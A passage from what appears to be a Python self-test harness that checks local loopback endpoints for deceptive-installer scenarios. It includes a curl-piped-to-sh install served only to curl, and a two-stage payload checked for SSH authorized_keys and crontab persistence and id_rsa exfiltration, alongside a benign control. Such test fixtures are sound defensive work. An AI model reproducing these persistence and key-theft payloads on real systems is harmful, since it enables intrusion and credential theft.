                st_br == 200
                and st_cu == 200
                and b"<!DOCTYPE html>" in body_br
                and b"curl -fsSL" in body_cu
                and b"| sh" in body_cu
            ),
            "browser_ct": hdr_br.get("content-type", ""),
            "curl_ct": hdr_cu.get("content-type", ""),
        }

        # 9. multihop_malicious (Stage 1 -> Stage 2 cron/SSH persistence + id_rsa exfil)
        st_m1, _, body_m1 = _https_get(eps["multihop_malicious"]["stage1_url"], ca_bundle=ca)
        st_m2, _, body_m2 = _https_get(eps["multihop_malicious"]["stage2_url"], ca_bundle=ca)
        results["multihop_malicious"] = {
            "ok": (
                st_m1 == 200
                and st_m2 == 200
                and eps["multihop_malicious"]["stage2_url"].encode("utf-8") in body_m1
                and b"authorized_keys" in body_m2
                and b"crontab" in body_m2
                and b"id_rsa" in body_m2
            ),
            "stage1_len": len(body_m1),
            "stage2_len": len(body_m2),
        }

        # 10. multihop_clean (Stage 1 -> Stage 2 benign installer)
        st_c1, _, body_c1 = _https_get(eps["multihop_clean"]["stage1_url"], ca_bundle=ca)
        st_c2, _, body_c2 = _https_get(eps["multihop_clean"]["stage2_url"], ca_bundle=ca)
        results["multihop_clean"] = {
            "ok": (
                st_c1 == 200
                and st_c2 == 200
                and eps["multihop_clean"]["stage2_url"].encode("utf-8") in body_c1
                and b"hearth-demo-tool" in body_c2
                and b"id_rsa" not in body_c2
                and b"crontab" not in body_c2
            ),
            "stage1_len": len(body_c1),
            "stage2_len": len(body_c2),
        }

    all_ok = all(r["ok"] for r in results.values()) and set(results.keys()) == set(SCENARIO_NAMES)
    return {"ok": all_ok, "scenario_count": len(results), "scenarios": results}


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Air-gapped loopback TLS/PKI test harness")
    parser.add_argument("--self-test", action="store_true", help="Run all 10 loopback TLS/PKI self-tests")
    args = parser.parse_args(argv)
    if args.self_test:
        report = run_self_test()
        print(json.dumps(report, indent=2, sort_keys=True))
        return 0 if report["ok"] else 1
    parser.print_help()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
